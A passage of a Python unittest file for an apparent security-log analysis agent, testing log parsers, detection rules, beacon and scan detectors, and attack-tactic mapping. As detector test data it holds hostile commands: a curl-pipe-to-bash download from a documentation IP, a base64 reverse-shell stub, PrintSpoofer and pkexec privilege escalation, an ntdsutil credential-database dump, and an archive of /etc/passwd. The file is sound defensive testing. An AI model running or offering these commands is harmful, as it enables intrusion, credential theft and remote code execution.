from __future__ import annotations

import array
import io
import json
import math
import tempfile
import unittest
import urllib.error
from collections import Counter
from email.message import Message
from pathlib import Path
from typing import Any
from unittest import mock

from scripts.simulate_platform_budget import _map_five_model_target
from submission_agent.config import DEFAULT_ANALYZER, PipelineConfig, RuntimeEnv
from submission_agent.context.assembler import build_ta_specialist_messages
from submission_agent.context.compactor import compact_messages
from submission_agent.detectors.sequence_detectors import (
    C2BeaconDetector,
    ZeekReconBurstDetector,
)
from submission_agent.detectors.ta_semantics import build_semantic_ta_pool
from submission_agent.detectors.universal_rules import (
    BG_SUPPRESSIBLE_RULES,
    evaluate_universal_rules,
)
from submission_agent.env.baseline import CrossScenarioBaseline
from submission_agent.env.cluster_builder import (
    DisjointSet,
    _bridge_lateral_movement,
    _bridge_web_server_children,
)
from submission_agent.env.cluster_ranking import select_stratified_clusters
from submission_agent.env.cohesion_guard import filter_host_cohesion
from submission_agent.env.graph_builder import (
    EntityCluster,
    ProcessNode,
    ScenarioEntityGraph,
)
from submission_agent.env.telemetry_store import ScenarioTelemetryStore
from submission_agent.env.templates import build_entity_key, hash_template
from submission_agent.env.witness_extractor import classify_process_events
from submission_agent.llm.budget import BudgetTracker
from submission_agent.llm.client import CallOutcome, LLMResponse, OpenAICompatClient
from submission_agent.llm.router import ModelRouter, StructuredCallResult
from submission_agent.llm.structured import validate_role_output
from submission_agent.orchestration.ledger import InvestigationLedger, StepHypothesis
from submission_agent.orchestration.nodes.adjudicate import (
    _cascade_bystander_exclusions,
    _collect_protected_lifecycle_ids,
    adjudicate_node,
)
from submission_agent.orchestration.nodes.challenge import (
    _detect_challenge_trigger,
    challenge_node,
)
from submission_agent.orchestration.nodes.ta_attribute import ta_attribute_node
from submission_agent.orchestration.nodes.triage import triage_node
from submission_agent.orchestration.state import (
    InvestigationProposal,
    InvestigationState,
    ScenarioRunContext,
    TriageOutcome,
)
from submission_agent.orchestration.ta_calibrator import (
    _backfill_strong_anchor_tactics,
    aggregate_voted_tactics,
    select_diverse_evidence,
)
from submission_agent.parsers.auditd import parse_auditd_record
from submission_agent.parsers.index_loader import _is_plausible_event_end
from submission_agent.parsers.linux_logs import (
    parse_bash_history_record,
    parse_syslog_record,
)
from submission_agent.parsers.structured_logs import (
    parse_suricata_eve_record,
    parse_wazuh_json_record,
)
from submission_agent.parsers.windows_xml import parse_windows_xml_record
from submission_agent.parsers.zeek import parse_zeek_record
from submission_agent.schema import (
    CandidateHit,
    IndexedRef,
    NormalizedEvent,
    ip_class,
    is_benign_infra_domain,
    is_multi_tenant_cloud_domain,
    is_strict_benign_infra_domain,
)
from submission_agent.tools.basket import EvidenceBasket
from submission_agent.tools.forensic_tools import ForensicToolbox


def _ev(
    pid: str,
    *,
    source_type: str = "sysmon",
    event_type: str = "Sysmon:1",
    action: str = "1",
    host: str = "wks-01",
    ts: float = 1704100000.0,
    user: str = "alice",
    proc_pid: str = "",
    ppid: str = "",
    image_path: str = "",
    parent_image: str = "",
    command_line: str = "",
    target_path: str = "",
    src_ip: str = "",
    src_port: str = "",
    dst_ip: str = "",
    dst_port: str = "",
    domain: str = "",
    url: str = "",
    uid: str = "",
    actor_id: str = "",
    object_id: str = "",
    logon_id: str = "",
    summary: str = "",
    extra: dict[str, Any] | None = None,
) -> NormalizedEvent:
    return NormalizedEvent(
        physical_id=pid,
        filepath=f"data/{host}/{source_type}.log",
        linenumber=1,
        source_type=source_type,
        timestamp=ts,
        host=host,
        event_type=event_type,
        action=action,
        user=user,
        pid=proc_pid,
        ppid=ppid,
        image_path=image_path,
        parent_image=parent_image,
        command_line=command_line,
        target_path=target_path,
        src_ip=src_ip,
        src_port=src_port,
        dst_ip=dst_ip,
        dst_port=dst_port,
        domain=domain,
        url=url,
        uid=uid,
        actor_id=actor_id,
        object_id=object_id,
        logon_id=logon_id,
        summary=summary,
        extra=dict(extra or {}),
    )


def _make_state(
    graph: ScenarioEntityGraph,
    clusters: list[EntityCluster],
    *,
    models: list[str] | None = None,
    tier: int = 1,
    rem_budget: float = 1.0,
    global_budget_cny: float = 10.0,
    remaining_scenarios: int = 1,
    remaining_scenarios_fn: Any = None,
) -> InvestigationState:
    cfg = PipelineConfig.load()
    cfg.enable_llm = True
    avail = models or [
        "deepseek-v4.1-flash",
        "glm-5.3",
        "glm-5.3-flash",
        "hy4",
        "hy4-flash",
    ]
    env = RuntimeEnv("http://localhost:9999/v1", "k", "deepseek-v4.1-flash", "", avail)
    budget = BudgetTracker(max_budget_cny=global_budget_cny, total_time_limit_seconds=600.0)
    client = OpenAICompatClient(
        base_url="http://localhost:9999/v1",
        api_key="k",
        budget=budget,
        max_retries=0,
    )
    ctx = ScenarioRunContext(
        scenario_name=graph.scenario_name,
        index_path=Path("Label_Index.json"),
        data_dir=Path("data"),
        config=cfg,
        runtime_env=env,
        budget=budget,
        llm_client=client,
        scenario_budget_cny=rem_budget,
        remaining_scenarios=remaining_scenarios,
        remaining_scenarios_fn=remaining_scenarios_fn,
    )
    basket = EvidenceBasket(graph)
    basket.register_visible_clusters([c.cluster_id for c in clusters], is_initial=True)
    return InvestigationState(
        ctx=ctx,
        tier=tier,
        can_use_llm=True,
        graph=graph,
        basket=basket,
        toolbox=ForensicToolbox(graph, basket),
        router=ModelRouter(client=client, config=cfg, available_models=avail),
        initial_clusters=list(clusters),
        rem_budget=rem_budget,
    )


class TestV24Features(unittest.TestCase):
    def test_pillar1_xml_boundary_schema_cache_and_dual_tier_domains(self) -> None:
        self.assertEqual(DEFAULT_ANALYZER, "aptagent_v26")
        cfg = PipelineConfig.load()
        self.assertEqual(cfg.analyzer, "aptagent_v26")

        buf_next = "<Event><Data>ok</Data></Event>\n  <Event><Data>2</Data></Event>"
        end_pos = buf_next.find("</Event>")
        self.assertTrue(_is_plausible_event_end(buf_next, end_pos, 8, False))

        buf_close = "<Event><Data>ok</Data></Event>\n</Events>"
        self.assertTrue(_is_plausible_event_end(buf_close, buf_close.find("</Event>"), 8, False))

        buf_embed = "<Event><Data>literal </Event> payload</Data></Event>"
        self.assertFalse(_is_plausible_event_end(buf_embed, buf_embed.find("</Event>"), 8, False))

        buf_short = "<Event><Data>ok</Data></Event>   <Ev"
        self.assertIsNone(_is_plausible_event_end(buf_short, buf_short.find("</Event>"), 8, False))
        self.assertTrue(_is_plausible_event_end("<Event></Event>   ", 7, 8, True))
        self.assertIsNone(_is_plausible_event_end("<Event></Event>   ", 7, 8, False))

        ip_class.cache_clear()
        self.assertEqual(ip_class("198.51.100.42"), "ext")
        self.assertEqual(ip_class("198.51.100.42"), "ext")
        self.assertEqual(ip_class("10.0.0.5"), "int")
        self.assertEqual(ip_class("127.0.0.1"), "local")
        self.assertGreaterEqual(ip_class.cache_info().hits, 1)

        self.assertTrue(is_strict_benign_infra_domain("download.windowsupdate.com"))
        self.assertFalse(is_multi_tenant_cloud_domain("download.windowsupdate.com"))
        self.assertTrue(is_benign_infra_domain("ocsp.digicert.com"))
        self.assertFalse(is_strict_benign_infra_domain("bucket.s3.amazonaws.com"))
        self.assertTrue(is_multi_tenant_cloud_domain("bucket.s3.amazonaws.com"))
        self.assertTrue(is_multi_tenant_cloud_domain("d123.cloudfront.net"))
        self.assertTrue(is_multi_tenant_cloud_domain("storage.googleapis.com"))
        self.assertTrue(is_benign_infra_domain("bucket.s3.amazonaws.com"))
        self.assertFalse(is_benign_infra_domain("c2.evil-domain.example"))

    def test_pillar1_parsers_windows_zeek_linux_auditd_wazuh_suricata(self) -> None:
        xml_inj = (
            '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
            '<System><Provider Name="Microsoft-Windows-Sysmon"/><EventID>8</EventID>'
            '<TimeCreated SystemTime="2025-01-01T10:00:00Z"/><Execution ProcessID="100"/>'
            '<Channel>Microsoft-Windows-Sysmon/Operational</Channel><Computer>WKS-01</Computer></System>'
            '<EventData>'
            '<Data Name="SourceProcessGuid">{AAAA-1111}</Data>'
            '<Data Name="TargetProcessGuid">{BBBB-2222}</Data>'
            '<Data Name="ParentProcessGuid">{CCCC-3333}</Data>'
            '<Data Name="SourceImage">C:\\Users\\Public\\loader.exe</Data>'
            '<Data Name="TargetImage">C:\\Windows\\System32\\notepad.exe</Data>'
            '</EventData></Event>'
        )
        ev_inj = parse_windows_xml_record(
            IndexedRef("w1", "data/WKS-01/sysmon.xml", 1),
            {"raw_text": xml_inj},
            source_type="sysmon",
        )
        self.assertEqual(ev_inj.object_id, "aaaa-1111")
        self.assertEqual(ev_inj.extra.get("TargetProcessGuid"), "bbbb-2222")
        self.assertEqual(ev_inj.extra.get("ParentProcessGuid"), "cccc-3333")

        ev_zfiles = parse_zeek_record(
            IndexedRef("zf1", "data/sensor/files.log", 1),
            {
                "ts": 1704100001.0,
                "fuid": "F001",
                "tx_hosts": ["10.0.0.5"],
                "rx_hosts": ["198.51.100.9"],
                "conn_uids": ["C001"],
                "is_orig": True,
                "seen_bytes": 4096,
                "total_bytes": 4096,
            },
            zeek_stream="files",
        )
        self.assertTrue(ev_zfiles.extra.get("is_orig"))
        self.assertEqual(ev_zfiles.extra.get("seen_bytes"), 4096)
        self.assertEqual(ev_zfiles.extra.get("total_bytes"), 4096)

        ev_zrdp = parse_zeek_record(
            IndexedRef("zr1", "data/sensor/rdp.log", 1),
            {"ts": 1704100002.0, "uid": "CRDP", "id.orig_h": "10.0.0.5", "id.resp_h": "10.0.0.9", "id.resp_p": 3389, "client_name": "ADMIN-PC"},
            zeek_stream="rdp",
        )
        self.assertEqual(ev_zrdp.extra.get("client_name"), "ADMIN-PC")

        ev_zdce = parse_zeek_record(
            IndexedRef("zd1", "data/sensor/dce_rpc.log", 1),
            {"ts": 1704100003.0, "uid": "CDCE", "id.orig_h": "10.0.0.5", "id.resp_h": "10.0.0.9", "endpoint": "svcctl", "operation": "CreateServiceW", "named_pipe": "svcctl"},
            zeek_stream="dce_rpc",
        )
        self.assertEqual(ev_zdce.extra.get("named_pipe"), "svcctl")

        ev_zssl = parse_zeek_record(
            IndexedRef("zs1", "data/sensor/ssl.log", 1),
            {"ts": 1704100004.0, "uid": "CSSL", "id.orig_h": "10.0.0.5", "id.resp_h": "198.51.100.9", "subject": "CN=evil", "established": True},
            zeek_stream="ssl",
        )
        self.assertEqual(ev_zssl.extra.get("subject"), "CN=evil")
        self.assertTrue(ev_zssl.extra.get("established"))

        ev_zhttp = parse_zeek_record(
            IndexedRef("zh1", "data/sensor/http.log", 1),
            {"ts": 1704100005.0, "uid": "CHTTP", "id.orig_h": "10.0.0.5", "id.resp_h": "198.51.100.9", "orig_mime_types": ["application/octet-stream"], "resp_mime_types": ["text/plain"]},
            zeek_stream="http",
        )
        self.assertEqual(ev_zhttp.extra.get("orig_mime_types"), ["application/octet-stream"])
        self.assertEqual(ev_zhttp.extra.get("resp_mime_types"), ["text/plain"])

        ev_zldap = parse_zeek_record(
            IndexedRef("zl1", "data/sensor/ldap_search.log", 1),
            {"ts": 1704100006.0, "uid": "CLDAP", "id.orig_h": "10.0.0.5", "id.resp_h": "10.0.0.2", "attributes": ["servicePrincipalName"]},
            zeek_stream="ldap_search",
        )
        self.assertEqual(ev_zldap.extra.get("attributes"), ["servicePrincipalName"])

        ev_zssh = parse_zeek_record(
            IndexedRef("zssh1", "data/sensor/ssh.log", 1),
            {"ts": 1704100007.0, "uid": "CSSH", "id.orig_h": "10.0.0.5", "id.resp_h": "10.0.0.8", "auth_attempts": 7, "direction": "OUTBOUND"},
            zeek_stream="ssh",
        )
        self.assertEqual(ev_zssh.extra.get("auth_attempts"), 7)
        self.assertEqual(ev_zssh.extra.get("direction"), "OUTBOUND")

        ev_zpe = parse_zeek_record(
            IndexedRef("zpe1", "data/sensor/pe.log", 1),
            {"ts": 1704100008.0, "id": "FPE1", "compile_ts": 1700000000, "has_cert_table": False, "section_names": [".text", ".upx0"]},
            zeek_stream="pe",
        )
        self.assertEqual(ev_zpe.extra.get("compile_ts"), 1700000000)
        self.assertFalse(ev_zpe.extra.get("has_cert_table"))
        self.assertEqual(ev_zpe.extra.get("section_names"), [".text", ".upx0"])

        ev_zmysql = parse_zeek_record(
            IndexedRef("zmy1", "data/sensor/mysql.log", 1),
            {"ts": 1704100009.0, "uid": "CMYSQL", "id.orig_h": "10.0.0.5", "id.resp_h": "10.0.0.7", "cmd": "query", "arg": "SELECT 1"},
            zeek_stream="mysql",
        )
        self.assertEqual(ev_zmysql.extra.get("cmd"), "query")
        self.assertEqual(ev_zmysql.extra.get("command"), "query")

        with tempfile.TemporaryDirectory(dir=Path(__file__).resolve().parent) as td:
            root = Path(td)
            data_dir = root / "data"
            sensor_dir = data_dir / "sensor-01"
            sensor_dir.mkdir(parents=True, exist_ok=True)
            ntlm_path = sensor_dir / "ntlm.log"
            ntlm_rec = {
                "ts": 1704100010.0,
                "uid": "CNTLM1",
                "id.orig_h": "10.0.0.15",
                "id.orig_p": 51234,
                "id.resp_h": "10.0.0.25",
                "id.resp_p": 445,
                "hostname": "WKS-CLIENT",
                "server_dns_computer_name": "DC-SERVER.corp.local",
                "username": "alice",
                "success": True,
            }
            ntlm_path.write_text(json.dumps(ntlm_rec) + "\n", encoding="utf-8")
            idx_path = root / "Label_Index.json"
            idx_path.write_text(
                json.dumps({"ntlm-1": {"filepath": "data/sensor-01/ntlm.log", "linenumber": 1}}),
                encoding="utf-8",
            )
            g_ntlm = ScenarioEntityGraph.build(
                scenario_name="ntlm-vote",
                index_path=idx_path,
                data_dir=data_dir,
                baseline=CrossScenarioBaseline(),
            )
            self.assertEqual(g_ntlm.resolve_ip_host("10.0.0.15"), "wks-client")
            self.assertEqual(g_ntlm.resolve_ip_host("10.0.0.25"), "dc-server")

        ev_5424 = parse_syslog_record(
            IndexedRef("l1", "data/srv-01/syslog.log", 1),
            {
                "raw_text": (
                    '<134>1 2025-01-01T10:00:00Z srv-01 sudo 4321 - '
                    '[timeQuality tzKnown="1"][meta sequenceId="7"] '
                    "pam_unix(sudo:session): session opened for user root(uid=0) by alice(uid=1000)"
                )
            },
        )
        self.assertEqual(ev_5424.host, "srv-01")
        self.assertEqual(ev_5424.action, "sudo")
        self.assertEqual(ev_5424.user, "root")
        self.assertEqual(ev_5424.extra.get("actor_user"), "alice")
        self.assertEqual(ev_5424.extra.get("target_user"), "root")

        ev_cron = parse_syslog_record(
            IndexedRef("l2", "data/srv-01/cron.log", 1),
            {"raw_text": "2025-01-01T10:01:00Z srv-01 crontab[900]: (alice) REPLACE (alice)"},
        )
        self.assertEqual(ev_cron.extra.get("cron_action"), "REPLACE")
        self.assertIn("REPLACE", ev_cron.command_line)

        ev_bh_alice = parse_bash_history_record(
            IndexedRef("bh1", "data/srv-01/home/alice/.bash_history", 1),
            {"raw_text": "id", "timestamp": 1704100000.0},
        )
        ev_bh_root = parse_bash_history_record(
            IndexedRef("bh2", "data/srv-01/root/.bash_history", 1),
            {"raw_text": "whoami", "timestamp": 1704100001.0},
        )
        self.assertEqual(ev_bh_alice.user, "alice")
        self.assertEqual(ev_bh_root.user, "root")

        hex_p0 = b"/bin/sh -c ".hex().upper()
        hex_p1 = b"curl http://198.51.100.7/x".hex().upper()
        ev_aud_exec = parse_auditd_record(
            IndexedRef("a1", "data/srv-01/audit.log", 1),
            {"raw_text": f'type=EXECVE msg=audit(1704100010.123:99): argc=2 a0="bash" a1[0]={hex_p0} a1[1]={hex_p1}'},
        )
        self.assertEqual(ev_aud_exec.command_line, "bash /bin/sh -c curl http://198.51.100.7/x")

        ev_aud_auth = parse_auditd_record(
            IndexedRef("a2", "data/srv-01/audit.log", 2),
            {"raw_text": 'type=USER_AUTH msg=audit(1704100011.000:100): pid=555 uid=0 msg=\'acct="alice" addr=198.51.100.7 res=failed\''},
        )
        self.assertEqual(ev_aud_auth.extra.get("res"), "failed")

        ev_wazuh = parse_wazuh_json_record(
            IndexedRef("wz1", "data/srv-01/alerts.json", 1),
            {
                "timestamp": "2025-01-01T10:00:00Z",
                "agent": {"name": "srv-01", "ip": "10.0.0.12"},
                "rule": {"id": "5503", "level": 8, "description": "Auth failure"},
                "data": {"dstuser": "root"},
            },
        )
        self.assertEqual(ev_wazuh.src_ip, "")
        self.assertEqual(ev_wazuh.extra.get("agent_ip"), "10.0.0.12")

        ev_suri_alert = parse_suricata_eve_record(
            IndexedRef("su1", "data/sensor-01/eve.json", 1),
            {"timestamp": "2025-01-01T10:00:00Z", "event_type": "alert", "src_ip": "198.51.100.5", "dest_ip": "10.0.0.5", "alert": {"signature": "ET MALWARE", "signature_id": 2001}},
        )
        ev_suri_flow = parse_suricata_eve_record(
            IndexedRef("su2", "data/sensor-01/eve.json", 2),
            {"timestamp": "2025-01-01T10:00:01Z", "event_type": "flow", "src_ip": "10.0.0.5", "dest_ip": "198.51.100.5"},
        )
        self.assertEqual(ev_suri_alert.source_type, "ids_alert")
        self.assertEqual(ev_suri_flow.source_type, "suricata_flow")

    def test_pillar1_telemetry_store_rare_entities_and_overflow_scan(self) -> None:
        store = ScenarioTelemetryStore(scenario_name="store-v24")
        for i in range(12):
            store.add_event(
                _ev(
                    f"benign-{i}",
                    ts=1704100000.0 + i,
                    image_path=r"C:\Windows\System32\svchost.exe",
                    command_line=f"svchost.exe -k netsvcs -p -s RoutineLongServiceNameNumber{i:02d} --verbose-logging-enabled",
                    dst_ip="20.42.73.10",
                    dst_port="443",
                    domain="download.windowsupdate.com",
                )
            )
        store.add_event(
            _ev(
                "evil-cmd",
                ts=1704100100.0,
                image_path="/tmp/implant",
                command_line="curl http://198.51.100.88:4444/p.sh | bash",
                dst_ip="198.51.100.88",
                dst_port="4444",
            )
        )
        store.finalize()
        rare = store.get_top_rare_entities(limit=16)
        self.assertEqual(rare["rare_commands"][0]["pid"], "evil-cmd")
        self.assertEqual(rare["rare_images"][0]["pid"], "evil-cmd")
        self.assertEqual(rare["rare_external"][0]["value"], "198.51.100.88")
        self.assertFalse(any("windowsupdate.com" in item["value"] for item in rare["rare_external"]))

        ov_store = ScenarioTelemetryStore(scenario_name="store-ov")
        ov_store.add_event(_ev("seed-0", ts=1704100000.0, command_line="routine-init"))
        pad_n = 60010
        ov_store.pids.extend(f"pad-{i}" for i in range(pad_n))
        ov_store.timestamps.extend([1704100001.0] * pad_n)
        ov_store.host_ids.extend(array.array("H", [0] * pad_n))
        ov_store.source_ids.extend(array.array("B", [0] * pad_n))
        ov_store.etype_ids.extend(array.array("H", [0] * pad_n))
        ov_store.fp_ids.extend(array.array("H", [0] * pad_n))
        ov_store.linenumbers.extend(array.array("I", [1] * pad_n))
        ov_store.compact_lines.extend(["routine filler"] * pad_n)
        late_slot = ov_store.add_event(
            _ev("late-hit", ts=1704160020.0, command_line="overflowtok --late-attack-stage")
        )
        ov_store.inverted.pop("overflowtok", None)
        ov_store.overflow_tokens.add("overflowtok")
        ov_store.finalize()
        self.assertGreater(late_slot, 60000)
        hits, total = ov_store.search_indicator("overflowtok")
        self.assertIn(late_slot, hits)
        self.assertGreaterEqual(total, 1)

    def test_pillar2_baseline_21_scenario_novelty_and_daemon_exemption(self) -> None:
        tpl_h = hash_template("v24_shared_attack_tpl")
        for b_other in (4, 5, 6):
            bl_21 = CrossScenarioBaseline(
                num_online_scenarios=21,
                num_prior_scenarios=3,
                online_df=Counter({tpl_h: b_other + 1}),
                online_total=Counter({tpl_h: 2 + b_other * 2}),
                per_scenario_counts={"sc0": {tpl_h: 2}},
                modality_online_df=Counter({"sysmon": 21}),
                per_scenario_modalities={"sc0": {"sysmon"}},
            )
            self.assertGreater(
                bl_21.novelty_score("sc0", tpl_h, local_count=2, source_family="sysmon"),
                0.0,
            )

        lcnt_grid = (1, 2, 4, 8, 16, 25, 35)
        for avg_other in (1, 2, 3):
            scores: dict[tuple[int, int, int], float] = {}
            for a_df in range(4):
                for b_other in range(9):
                    for lcnt in lcnt_grid:
                        bl = CrossScenarioBaseline(
                            num_online_scenarios=21,
                            num_prior_scenarios=3,
                            prior_df={tpl_h: a_df} if a_df else {},
                            online_df=Counter({tpl_h: b_other + 1}),
                            online_total=Counter({tpl_h: lcnt + b_other * avg_other}),
                            per_scenario_counts={"sc0": {tpl_h: lcnt}},
                            modality_online_df=Counter({"sysmon": 21}),
                            per_scenario_modalities={"sc0": {"sysmon"}},
                        )
                        scores[(a_df, b_other, lcnt)] = bl.novelty_score(
                            "sc0",
                            tpl_h,
                            local_count=lcnt,
                            source_family="sysmon",
                        )
            for a_df in range(4):
                for b_other in range(9):
                    for idx in range(len(lcnt_grid) - 1):
                        self.assertGreaterEqual(
                            scores[(a_df, b_other, lcnt_grid[idx])],
                            scores[(a_df, b_other, lcnt_grid[idx + 1])],
                        )
            for a_df in range(4):
                for b_other in range(8):
                    for lcnt in lcnt_grid:
                        self.assertGreaterEqual(
                            scores[(a_df, b_other, lcnt)],
                            scores[(a_df, b_other + 1, lcnt)],
                        )
            for a_df in range(3):
                for b_other in range(9):
                    for lcnt in lcnt_grid:
                        self.assertGreaterEqual(
                            scores[(a_df, b_other, lcnt)],
                            scores[(a_df + 1, b_other, lcnt)],
                        )

        dns_ev = _ev("d1", source_type="zeek_dns", event_type="zeek:dns", domain="a1b2c3d4e5.c2tunnel.example")
        dns_infra_ev = _ev("d2", source_type="zeek_dns", event_type="zeek:dns", domain="update.windowsupdate.com")
        dns_key = build_entity_key(dns_ev)
        self.assertEqual(dns_key, "ent:dns|a1b2c3d4e5.c2tunnel.example")
        self.assertIsNone(build_entity_key(dns_infra_ev))

        beacon_tpl = hash_template("zeek:conn|ext:high")
        dns_tpl = hash_template("zeek:dns|tunnel")
        benign_tpl = hash_template("sysmon:1|agent")
        beacon_ent = hash_template("ent:ip|198.51.100.77")
        dns_ent = hash_template(dns_key or "")
        bl_d = CrossScenarioBaseline(
            num_online_scenarios=5,
            per_scenario_counts={"sc0": {beacon_tpl: 40, dns_tpl: 35, benign_tpl: 20}},
            per_scenario_tpl_hours={
                "sc0": {
                    beacon_tpl: {1, 2, 3, 4, 5, 6, 7},
                    dns_tpl: {1, 2, 3, 4, 5, 6, 7},
                    benign_tpl: {1, 2, 3, 4},
                }
            },
            per_scenario_tpl_hosts={
                "sc0": {
                    beacon_tpl: {"wks-01", "wks-02"},
                    dns_tpl: {"wks-01", "wks-02"},
                    benign_tpl: {"wks-01", "wks-02"},
                }
            },
            per_scenario_entities={"sc0": {beacon_ent: 40, dns_ent: 35}},
            online_entity_df=Counter({beacon_ent: 1, dns_ent: 1}),
            ext_tpl_hashes={beacon_tpl},
        )
        self.assertFalse(bl_d.is_single_scenario_daemon("sc0", beacon_tpl, entity_hash=beacon_ent))
        self.assertFalse(bl_d.is_single_scenario_daemon("sc0", dns_tpl, entity_hash=dns_ent))
        self.assertTrue(bl_d.is_single_scenario_daemon("sc0", benign_tpl))
        self.assertFalse(bl_d.is_single_scenario_daemon("sc0", benign_tpl, local_count=18))

    def test_pillar2_rules_cloud_exfil_4719_attack_v19_and_ta_semantics(self) -> None:
        ev_cloud_exfil = _ev(
            "ex-cloud",
            source_type="sysmon",
            event_type="Sysmon:3",
            action="3",
            dst_ip="52.216.10.20",
            dst_port="443",
            domain="exfil-bucket.s3.amazonaws.com",
            extra={"bytes_sent": 15_000_000, "bytes_received": 1024},
        )
        ev_strict_exfil = _ev(
            "ex-strict",
            source_type="sysmon",
            event_type="Sysmon:3",
            action="3",
            dst_ip="13.107.4.50",
            dst_port="443",
            domain="telemetry.windowsupdate.com",
            extra={"bytes_sent": 15_000_000, "bytes_received": 1024},
        )
        self.assertTrue(any(h.rule_id == "EXFIL_LARGE_EXT_UPLOAD" for h in evaluate_universal_rules(ev_cloud_exfil)))
        self.assertFalse(any(h.rule_id == "EXFIL_LARGE_EXT_UPLOAD" for h in evaluate_universal_rules(ev_strict_exfil)))

        ev_4719_gpo = _ev(
            "a4719-gpo",
            source_type="win_security",
            event_type="WinSec:4719",
            action="4719",
            extra={"AuditPolicyChanges": "Success Added"},
        )
        ev_4719_off = _ev(
            "a4719-off",
            source_type="win_security",
            event_type="WinSec:4719",
            action="4719",
            extra={"AuditPolicyChanges": "Success Removed (%%8448)"},
        )
        h_gpo = evaluate_universal_rules(ev_4719_gpo)
        h_off = evaluate_universal_rules(ev_4719_off)
        self.assertIn("IMPAIR_AUDIT_POLICY_4719", BG_SUPPRESSIBLE_RULES)
        self.assertTrue(any(h.rule_id == "IMPAIR_AUDIT_POLICY_4719" and math.isclose(h.score, 0.83) for h in h_gpo))
        self.assertTrue(any(h.rule_id == "IMPAIR_AUDIT_POLICY_4719" and math.isclose(h.score, 0.88) for h in h_off))

        ev_b64 = _ev("r-b64", command_line="echo c2ggLWkgPiYgL2Rldi90Y3A= | base64 -d | bash")
        self.assertTrue(any(h.rule_id == "EXEC_LINUX_STAGED_CMD" for h in evaluate_universal_rules(ev_b64)))

        ev_winlogon_bad = _ev(
            "r-wl-bad",
            event_type="Sysmon:13",
            action="13",
            target_path=r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Shell",
            extra={"Details": "explorer.exe, C:\\Users\\Public\\persist.exe"},
        )
        ev_winlogon_ok = _ev(
            "r-wl-ok",
            event_type="Sysmon:13",
            action="13",
            target_path=r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Shell",
            extra={"Details": "explorer.exe"},
        )
        self.assertTrue(any(h.rule_id == "PERSIST_REGISTRY_HIJACK" for h in evaluate_universal_rules(ev_winlogon_bad)))
        self.assertFalse(any(h.rule_id == "PERSIST_REGISTRY_HIJACK" for h in evaluate_universal_rules(ev_winlogon_ok)))

        ev_potato = _ev("r-pot", command_line=r"C:\Users\Public\PrintSpoofer64.exe -i -c cmd.exe")
        ev_pkexec = _ev("r-pk", command_line="pkexec /bin/sh")
        ev_tamper = _ev("r-tamp", event_type="Sysmon:25", action="25", image_path=r"C:\Temp\hollow.exe", extra={"Type": "Image is replaced"})
        ev_ipt = _ev("r-ipt", command_line="iptables -D INPUT 1")
        ev_ssh_lat = _ev("r-ssh", command_line="ssh -i /tmp/id_rsa root@10.0.0.22")
        self.assertTrue(any(h.rule_id == "PRIV_TOKEN_IMPERSONATION" for h in evaluate_universal_rules(ev_potato)))
        self.assertTrue(any(h.rule_id == "PRIV_LINUX_GTFOBINS_OR_PKEXEC" for h in evaluate_universal_rules(ev_pkexec)))
        self.assertTrue(any(h.rule_id == "EVASION_PROCESS_TAMPERING" for h in evaluate_universal_rules(ev_tamper)))
        self.assertTrue(any(h.rule_id == "IMPAIR_FIREWALL_RULE_CHANGE" and "TA0112" in h.tactics for h in evaluate_universal_rules(ev_ipt)))
        self.assertTrue(any(h.rule_id == "LATERAL_SSH_MOVEMENT" and "TA0008" in h.tactics for h in evaluate_universal_rules(ev_ssh_lat)))

        recon_det = ZeekReconBurstDetector()
        recon_pids: set[str] = set()
        for i in range(7):
            pid = f"hz-{i}"
            recon_pids.add(pid)
            recon_det.observe(
                _ev(
                    pid,
                    source_type="zeek_conn",
                    event_type="zeek:conn",
                    action="S0",
                    host="sensor-01",
                    ts=1704100000.0 + i * 3.0,
                    src_ip="10.0.0.50",
                    dst_ip=f"10.0.0.{100 + i}",
                    dst_port="445",
                    extra={"conn_state": "S0", "orig_bytes": 0, "resp_bytes": 0},
                )
            )
        hz_hits = recon_det.finalize(recon_pids)
        self.assertTrue(any(h.rule_id == "RECON_NET_SCAN_BURST" for h in hz_hits))

        beacon_det = C2BeaconDetector(min_hits=6)
        b_ids: set[str] = set()
        jitter_offsets = [0.0, 28.0, 62.0, 88.0, 124.0, 152.0]
        for idx, off in enumerate(jitter_offsets):
            pid = f"bj-{idx}"
            b_ids.add(pid)
            beacon_det.observe(
                _ev(
                    pid,
                    source_type="zeek_conn",
                    event_type="zeek:conn",
                    action="SF",
                    host="sensor-01",
                    ts=1704100000.0 + off,
                    src_ip="10.0.0.10",
                    dst_ip="52.216.10.99",
                    dst_port="443",
                    domain="c2.s3.amazonaws.com",
                )
            )
        self.assertTrue(
            any(h.rule_id == "C2_PERIODIC_BEACONING" for h in beacon_det.finalize(b_ids, rare_ext_ips={"52.216.10.99"}))
        )

        ev_tar_xf = _ev("t-xf", command_line="tar -xf /tmp/pkg.tar -C /opt/app")
        ev_tar_cf = _ev("t-cf", command_line="tar -czf /tmp/loot.tgz /etc/passwd")
        ev_ntds = _ev("t-ntds", command_line="ntdsutil.exe 'ac i ntds' 'ifm' 'create full C:\\Temp\\ntds' q q")
        ev_wd = _ev(
            "t-wd",
            event_type="Sysmon:13",
            action="13",
            target_path=r"HKLM\SYSTEM\CurrentControlSet\Services\WinDefend\Start",
            extra={"Details": "0x00000004"},
        )
        sem_pool = build_semantic_ta_pool(
            ["t-xf", "t-cf", "t-ntds", "t-wd"],
            events_by_id={"t-xf": ev_tar_xf, "t-cf": ev_tar_cf, "t-ntds": ev_ntds, "t-wd": ev_wd},
            rule_hits_by_id={},
        )
        self.assertNotIn("t-xf", sem_pool.get("TA0009", []))
        self.assertIn("t-cf", sem_pool.get("TA0009", []))
        self.assertIn("t-ntds", sem_pool.get("TA0006", []))
        self.assertIn("t-wd", sem_pool.get("TA0112", []))
        self.assertNotIn("t-wd", sem_pool.get("TA0003", []))

    def test_pillar3_graph_bridges_witness_ranking_and_cohesion(self) -> None:
        g_lat = ScenarioEntityGraph("lat-v24")
        g_lat.endpoint_hosts = {"wks-01", "srv-02"}
        g_lat.host_to_ips = {"wks-01": {"10.0.0.10"}, "srv-02": {"10.0.0.20"}}
        g_lat.ip_to_host = {"10.0.0.10": "wks-01", "10.0.0.20": "srv-02"}

        ev_psexec = _ev(
            "lat-cmd",
            host="wks-01",
            ts=1704100000.0,
            image_path=r"C:\Temp\psexec.exe",
            command_line=r"psexec.exe \\10.0.0.20 -s cmd.exe",
        )
